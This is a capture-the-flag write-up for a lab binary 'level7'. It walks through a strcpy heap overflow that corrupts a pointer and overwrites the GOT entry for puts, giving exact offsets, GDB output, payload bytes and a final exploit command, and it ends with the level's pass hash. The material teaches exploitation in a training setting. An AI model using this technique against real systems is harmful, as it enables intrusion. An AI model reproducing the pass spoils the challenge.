# Intro

This guide describes the process used to exploit a heap-based buffer overflow vulnerability in the `level7` executable. The vulnerability allows corruption of heap metadata and adjacent structures due to unsafe usage of `strcpy()` on undersized heap allocations.

The objective is to overwrite a Global Offset Table (GOT) entry so execution flow is redirected into the hidden function `m`, ultimately achieving arbitrary code execution.

# Exploit

The `level7` binary contains a heap overflow vulnerability caused by copying user-controlled data into fixed-size heap buffers using `strcpy()`.

Because the copy operation performs no bounds checking, it becomes possible to:

- overflow adjacent heap structures
- overwrite internal pointers
- gain an arbitrary write primitive
- hijack execution flow through GOT overwriting

---

# Type of Exploit

## Heap Buffer Overflow

The vulnerability originates from dynamically allocated heap buffers that are too small for the copied input.

The program allocates fixed 8-byte chunks and then copies attacker-controlled data into them using:

```c
strcpy(buffer, argv[1]);
```

Since `strcpy()` only stops at a null terminator (`\x00`) and performs no length validation, data larger than the allocated buffer spills into adjacent heap memory.

This allows corruption of nearby heap structures.

---

## Arbitrary Write Primitive

Two heap structures are allocated sequentially.

The second structure contains:

- an integer ID
- a pointer to another buffer

By overflowing the first heap buffer, the pointer inside the second structure can be overwritten.

When the program later executes another `strcpy()` using `argv[2]`, the write destination becomes attacker-controlled.

This creates a classic:

```text
Write-What-Where Primitive
```

Where:

- attacker controls WHAT is written
- attacker controls WHERE it is written

---

## GOT Hijacking

Dynamically linked binaries use the Global Offset Table (GOT) to resolve function addresses at runtime.

The GOT is writable.

Using the arbitrary write primitive, the exploit overwrites the GOT entry for `puts()` with the address of the hidden function `m`.

After corruption:

```text
puts() → m()
```

Any later call to `puts()` redirects execution into the target function.

# Step by step

## Step 0 – Execute the Binary with Random Input

The binary should first be tested with normal arguments to observe behavior.

Example:

```bash
./level7 AAAA BBBB
```

The program executes normally without crashing.

---

## Step 1 - Analyzing the memory with dissasembly



Before exploiting the binary, we must understand how the program saves and links the allocated memory using the stack and registers.

```bash
objdump -d level7
```

Looking at the disassembly of main:
```bash
8048531: call   80483f0 <malloc@plt>      ; First allocation
8048536: mov    %eax,0x1c(%esp)           ; Save Buffer 1 address to stack
...
804854b: call   80483f0 <malloc@plt>      ; Second allocation
8048550: mov    %eax,%edx                 ; Save Structure 2 address to %edx register
...
8048552: mov    0x1c(%esp),%eax           ; Load Buffer 1 address into %eax
8048556: mov    %edx,0x4(%eax)            ; Write Structure 2 address into Buffer 1 at offset 0x4
```

The compiler does not save both mallocs to the same spot. It uses the stack `(0x1c)` to keep track of the first "master" buffer, and then uses that buffer's internal memory `(at offset 0x4)` to store the pointer to the second structure.

---

## Step 2 – Identify the Heap Overflow

The vulnerability exists because the program allocates small heap buffers and copies user input without bounds checking.

Example vulnerable code:

```c
char *buffer = malloc(8);
strcpy(buffer, argv[1]);
```

Because the allocation is only 8 bytes, any larger input overflows into adjacent heap memory.

---

## Step 3 – Analyze Heap Layout
The binary allocates two structures sequentially on the heap.

Structure Layout
```text
[ Buffer 1 ][ Struct 2 ]
```
The second structure contains:

```text
[ ID ][ Pointer ]
```

By overflowing Buffer 1, the pointer inside Struct 2 becomes controllable.

This is the critical primitive used for exploitation.

---

## Step 4 - Determine buffer distance with a cyclic pattern
When heap metadata or internal alignment makes manual calculation unreliable, the most precise way to find the exact overflow offset is by using a cyclic pattern. This technique identifies exactly which bytes of your input overwrite a specific memory location by inspecting the CPU registers after a crash.

### 1. Generate a Cyclic Pattern
Use a predictable string of 4-byte blocks to easily map your input to the crash. For this binary, use:
```
0000111122223333444455556666777788889999
```
### 2. Trigger the Crash in GDB
Run the binary in GDB, providing this pattern as the first argument (argv[1]), and a dummy address for the second argument `(argv[2])`:
```bash
gdb -q ./level7
(gdb) run $'0000111122223333444455556666777788889999' $'\xf4\x84\x04\x08'
```

### 3. Analyze the Register State
When the program crashes, it will attempt to use your corrupted pointer. Run 

```gdb
info registers
```
to see which block of your pattern was loaded into the pointer register.

```
* Example Output: edx 0x35353535
* This confirms your 5555 block is the one currently overwriting the target pointer.
```
### 4. Identify the Offset
Count the bytes in your pattern up to the block that appeared in the register:

```text
Pattern | Bytes
0000    | 4
1111    | 4
2222    | 4
3333    | 4
4444    | 4
Total   | 20 bytes
```

### 5. Verify via Disassembly
The crash is triggered by the instruction that attempts to dereference your corrupted address. In GDB, use 'disassemble' to confirm the flow:

```bash
0x080485a0: call 0x80483e0 <strcpy@plt>  ; 1. The overflow occurs here
0x080485a5: mov  0x1c(%esp),%eax         ; 2. Load the corrupted pointer into %eax
0x080485a9: mov  (%eax),%edx             ; 3. DEREFERENCE: The Crash
```

Explanation:
1. The overflow (strcpy) spills your pattern into the heap, overwriting the pointer the program intends to use.
2. The instruction at `0x080485a5` loads your corrupted value `(0x35353535)` into `%eax`.
3. The instruction at `0x080485a9` (the crash point) attempts to read from the address stored in `%eax`. Because `0x35353535` is not a valid memory address, the CPU triggers a Segmentation Fault. 

With an offset of 20 bytes, you now know that the first 20 bytes of your payload must be padding, and the next 4 bytes will be the target memory address for your arbitrary write.

---

## Step 4 – Identify Target Function and GOT Entry

### Target Function (`m`)

With command:
```bash
objdump -d level7
```
We can find function `<m>` in disassembly:
```gdb
080484f4 <m>:
 80484f4:	55                   	push   %ebp
 80484f5:	89 e5                	mov    %esp,%ebp
 80484f7:	83 ec 18             	sub    $0x18,%esp
 80484fa:	c7 04 24 00 00 00 00 	movl   $0x0,(%esp)
 8048501:	e8 ca fe ff ff       	call   80483d0 <time@plt>
 8048506:	ba e0 86 04 08       	mov    $0x80486e0,%edx
 804850b:	89 44 24 08          	mov    %eax,0x8(%esp)
 804850f:	c7 44 24 04 60 99 04 	movl   $0x8049960,0x4(%esp)
 8048516:	08 
 8048517:	89 14 24             	mov    %edx,(%esp)
 804851a:	e8 91 fe ff ff       	call   80483b0 <printf@plt>
 804851f:	c9                   	leave  
 8048520:	c3                   	ret    
```

The hidden function is located at:

```text
0x080484f4
```

This function acts as the "win" function.

---

### GOT Entry (`puts@got.plt`)

With command:
```bash
objdump -R level7
```
We can find address of function `puts()` in Dynamic Relocation Tecords:
```gdb
DYNAMIC RELOCATION RECORDS
OFFSET   TYPE              VALUE 
08049904 R_386_GLOB_DAT    __gmon_start__
08049914 R_386_JUMP_SLOT   printf
08049918 R_386_JUMP_SLOT   fgets
0804991c R_386_JUMP_SLOT   time
08049920 R_386_JUMP_SLOT   strcpy
08049924 R_386_JUMP_SLOT   malloc
08049928 R_386_JUMP_SLOT   puts
0804992c R_386_JUMP_SLOT   __gmon_start__
08049930 R_386_JUMP_SLOT   __libc_start_main
08049934 R_386_JUMP_SLOT   fopen
```

The GOT entry to overwrite is:

```text
0x08049928
```

This is the runtime-resolved address for `puts()`.

---

## Step 5 – Build payloads

The exploit works in two stages:

### Stage 1 – Overflow Heap Buffer

`argv[1]` overflows Buffer 1 and overwrites the pointer in Struct 2.

### Payload Breakdown

The target address must match the memory layout requirements of the local x86 32-bit architecture.

| Component | Purpose |
|---|---|
| `00001111222233334444` | Padding to reach adjacent structure (20 bytes) |
| `\x28\x99\x04\x08` | Address of `puts@got.plt` |


Payload:

```text
00001111222233334444\x28\x99\x04\x08
```
After the overflow:

```text
Struct2->pointer = 0x08049928
```

---

### Stage 2 – Arbitrary Write

The program later executes:

```c
strcpy(struct2->pointer, argv[2]);
```

Because the pointer was corrupted, `argv[2]` is written directly into the GOT entry. Writing a address of the function `<m>` will make the program execute function `<m>`instead of puts  

The target address must match the memory layout requirements of the local x86 32-bit architecture.

Payload:

```text
\xf4\x84\x04\x08
```

---

## Step 6 – Final Payload

### `argv[1]`

```text
00001111222233334444\x28\x99\x04\x08
```

### `argv[2]`

```text
\xf4\x84\x04\x08
```

Final exploit command:

```bash
./level7 $(python -c 'print "00001111222233334444" + "\x28\x99\x04\x08"') $(python -c 'print "\xf4\x84\x04\x08"')
```

---

## Step 7 – Execute Final Exploit

Run the exploit again:

```bash
./level7 $'00001111222233334444\x28\x99\x04\x08' $'\xf4\x84\x04\x08'
```

# Exploit Execution Flow

After execution:

1. Buffer 1 overflows successfully
2. Pointer in Struct 2 is overwritten
3. `argv[2]` overwrites `puts@got.plt`
4. GOT entry for `puts()` now points to `m`
5. Program later calls `puts()`
6. Execution redirects into `m`

# Why this works

This exploit abuses a heap buffer overflow caused by copying oversized input into a small heap allocation using `strcpy()`. The overflow corrupts a pointer in an adjacent heap structure, giving the attacker an arbitrary write primitive. Using this primitive, the exploit overwrites the GOT entry for `puts()` with the address of a hidden function `m()`. When the program later calls `puts()`, execution is redirected into the attacker-controlled function.

# Pass
```text
5684af5cb4c8679958be4abe6373147ab52d95768e047820bf382e44fa8d8fb9
```